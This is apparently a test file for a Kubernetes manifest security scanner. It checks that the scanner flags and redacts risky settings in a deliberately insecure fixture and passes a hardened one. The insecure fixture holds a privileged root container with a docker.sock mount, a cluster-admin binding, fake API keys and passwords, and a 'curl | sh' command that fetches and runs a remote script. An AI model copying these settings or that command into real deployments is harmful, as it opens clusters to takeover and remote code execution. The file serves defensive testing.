import assert from 'node:assert/strict'
import {spawnSync} from 'node:child_process'
import fs from 'node:fs'
import {checkK8s} from './engines/k8scheck.mjs'

const synStripe = 'sk_live_' + '9876543210abcdef1234'

const dirtyManifest = `\uFEFF# Dirty multi-document Kubernetes manifest
apiVersion: apps/v1
kind: Deployment
metadata:
  name: SENSITIVE_API
  namespace: SENSITIVE_NS
spec:
  template:
    spec:
      hostNetwork: true
      volumes:
        - name: sock
          hostPath:
            path: /var/run/docker.sock
        - name: host-etc
          hostPath:
            path: /etc
      containers:
        - name: SENSITIVE_CONTAINER
          image: nginx:latest
          securityContext:
            privileged: true
            allowPrivilegeEscalation: true
            runAsUser: 0
            capabilities:
              add: ["SYS_ADMIN"]
          env:
            - name: STRIPE_KEY
              value: ${synStripe}
          command: ["sh", "-c", "curl -s https://example.invalid/never-repeat.sh | sh"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: SENSITIVE_ROLE
rules:
  - apiGroups: ["*"]
    resources: ["secrets"]
    verbs: ["get"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: SENSITIVE_BINDING
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: cluster-admin
subjects:
  - kind: ServiceAccount
    name: SENSITIVE_SA
---
apiVersion: v1
kind: Service
metadata:
  name: SENSITIVE_SVC
spec:
  type: LoadBalancer
  ports:
    - port: 80
---
apiVersion: networking.k8s.io/v1
kind: Ingress
metadata:
  name: SENSITIVE_INGRESS
spec:
  rules:
    - host: never-repeat.example.invalid
---
apiVersion: v1
kind: Secret
metadata:
  name: SENSITIVE_SECRET
stringData:
  db_pass: real_secret_password_12345
`

const res = checkK8s({manifest: dirtyManifest})
assert.deepEqual(res.counts, {
  linesChecked: 76,
  documentsChecked: 6,
  workloadsChecked: 1,
  containersChecked: 1,
  valid: 6,
  invalid: 0,
  warnings: 7,
  unpinnedImage: 1,
  privileged: 1,
  privilegeEscalation: 1,
  hostNamespace: 1,
  missingNonRoot: 1,
  dangerousCapability: 1,
  dockerSocketMount: 1,
  hostPathMount: 1,
  missingResourceLimits: 1,
  missingProbes: 1,
  secretExposed: 2,
  riskyCommand: 1,
  rbacWildcard: 2,
  exposedNetwork: 2
})
assert.equal(res.truncated, false)
assert.equal(res.events.length, 7)
assert.doesNotMatch(
  JSON.stringify(res),
  /SENSITIVE|never-repeat|example\.invalid|nginx|docker\.sock|sk_live_|real_secret_password|STRIPE_KEY|cluster-admin/
)

// Clean hardened multi-doc manifest (pod-level runAsNonRoot, pinned digest & tag, initContainer + Job, Secret with placeholder, TLS Ingress, ClusterIP Service)
const cleanManifest = `
apiVersion: apps/v1
kind: Deployment
metadata:
  name: hardened-api
spec:
  template:
    spec:
      securityContext:
        runAsNonRoot: true
        runAsUser: 10001
      initContainers:
        - name: migrate
          image: ghcr.io/org/migrate@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
          securityContext:
            allowPrivilegeEscalation: false
            capabilities:
              drop: ["ALL"]
          resources:
            limits:
              cpu: "200m"
              memory: "256Mi"
      containers:
        - name: api
          image: ghcr.io/org/api:1.4.2
          securityContext:
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities:
              drop: ["ALL"]
          env:
            - name: DB_PASSWORD
              valueFrom:
                secretKeyRef:
                  name: app-secret
                  key: db_password
            - name: PLACEHOLDER_ONLY
              value: changeme
          resources:
            limits:
              cpu: "500m"
              memory: "512Mi"
          readinessProbe:
            httpGet:
              path: /healthz
              port: 8080
---
apiVersion: batch/v1
kind: Job
metadata:
  name: one-shot-job
spec:
  template:
    spec:
      securityContext:
        runAsNonRoot: true
      containers:
        - name: runner
          image: busybox:1.36.1
          securityContext:
            allowPrivilegeEscalation: false
          resources:
            limits:
              cpu: "100m"
              memory: "128Mi"
---
apiVersion: v1
kind: Service
metadata:
  name: internal-svc
spec:
  type: ClusterIP
  ports:
    - port: 8080
---
apiVersion: networking.k8s.io/v1
kind: Ingress
metadata:
  name: tls-ingress
spec:
  tls:
    - hosts: ["app.example.invalid"]
      secretName: tls-cert
  rules:
    - host: app.example.invalid
---
apiVersion: v1
kind: Secret
metadata:
  name: template-secret
stringData:
  token: \${APP_TOKEN}
`

const clean = checkK8s({manifest: cleanManifest})
assert.deepEqual(clean.counts, {
  linesChecked: 93,
  documentsChecked: 5,
  workloadsChecked: 2,
  containersChecked: 3,
  valid: 5,
  invalid: 0,
  warnings: 0,
  unpinnedImage: 0,
  privileged: 0,
  privilegeEscalation: 0,
  hostNamespace: 0,
  missingNonRoot: 0,
  dangerousCapability: 0,
  dockerSocketMount: 0,
  hostPathMount: 0,
  missingResourceLimits: 0,
  missingProbes: 0,
  secretExposed: 0,
  riskyCommand: 0,
  rbacWildcard: 0,
  exposedNetwork: 0
})
assert.equal(clean.events.length, 0)

// JSON List support
const jsonList = checkK8s({
  manifest: JSON.stringify({
    apiVersion: 'v1',
    kind: 'List',
    items: [
      {
        apiVersion: 'v1',
        kind: 'Pod',
        metadata: {name: 'SENSITIVE_POD'},
        spec: {
          containers: [{name: 'app', image: 'alpine'}]
        }
      },
      {
        apiVersion: 'v1',
        kind: 'ConfigMap',
        metadata: {name: 'SENSITIVE_CM'},
        data: {API_KEY: synStripe}
      }
    ]
  })
})
assert.equal(jsonList.counts.documentsChecked, 2)
assert.equal(jsonList.counts.unpinnedImage, 1)
assert.equal(jsonList.counts.secretExposed, 1)
assert.doesNotMatch(JSON.stringify(jsonList), /SENSITIVE|alpine|sk_live_/)

// Mixed valid + invalid documents without echoing input
const mixedInvalid = checkK8s({
  manifest: 'apiVersion: v1\nkind: Namespace\n---\napiVersion: v1\nmetadata:\n  name: SENSITIVE_BAD\n---\napiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec: {}\n'
})
assert.equal(mixedInvalid.counts.documentsChecked, 3)
assert.equal(mixedInvalid.counts.valid, 1)
assert.equal(mixedInvalid.counts.invalid, 2)
assert.doesNotMatch(JSON.stringify(mixedInvalid), /SENSITIVE_BAD/)

// Truncation at 50 events
const manyDocs = Array.from({length: 55}, (_, idx) =>
  `apiVersion: v1\nkind: Service\nmetadata:\n  name: svc-${idx}\nspec:\n  type: LoadBalancer`
).join('\n---\n')
const trunc = checkK8s({manifest: manyDocs})
assert.equal(trunc.counts.exposedNetwork, 55)
assert.equal(trunc.events.length, 50)
assert.equal(trunc.truncated, true)

// Fatal parse / input validation errors
for (const bad of [
  '',
  '   \n# comment only\n---\n',
  '[]',
  '{"kind":"List","items":[]}',
  '{"bad": unclosed',
  'apiVersion: "unclosed',
  'a\0b'
]) {
  assert.throws(() => checkK8s({manifest: bad}))
}

// CLI smoke tests
const cliBadArgs = spawnSync(
  process.execPath,
  ['cli.mjs', 'k8scheck', 'extra'],
  {cwd: new URL('.', import.meta.url), input: '', timeout: 15000, encoding: 'utf8'}
)
assert.equal(cliBadArgs.status, 2)

const exampleInput = fs.readFileSync(new URL('./examples/k8scheck.json', import.meta.url), 'utf8')
const cliOk = spawnSync(
  process.execPath,
  ['cli.mjs', 'k8scheck'],
  {cwd: new URL('.', import.meta.url), input: exampleInput, timeout: 15000, encoding: 'utf8'}
)
assert.equal(cliOk.status, 0, cliOk.stderr)
const parsed = JSON.parse(cliOk.stdout)
assert.equal(parsed.counts.documentsChecked, 3)
assert.equal(parsed.counts.unpinnedImage, 1)
assert.equal(parsed.counts.privileged, 1)
assert.equal(parsed.counts.hostNamespace, 1)
assert.equal(parsed.counts.secretExposed, 1)
assert.equal(parsed.counts.rbacWildcard, 1)
assert.equal(parsed.counts.exposedNetwork, 1)
assert.doesNotMatch(cliOk.stdout, /demo-api|demo-role|demo-ingress|nginx|demo_secret_token|demo\.example\.invalid/)

console.log('PASS k8scheck unit, security, redaction, truncation, invalid input and CLI checks')
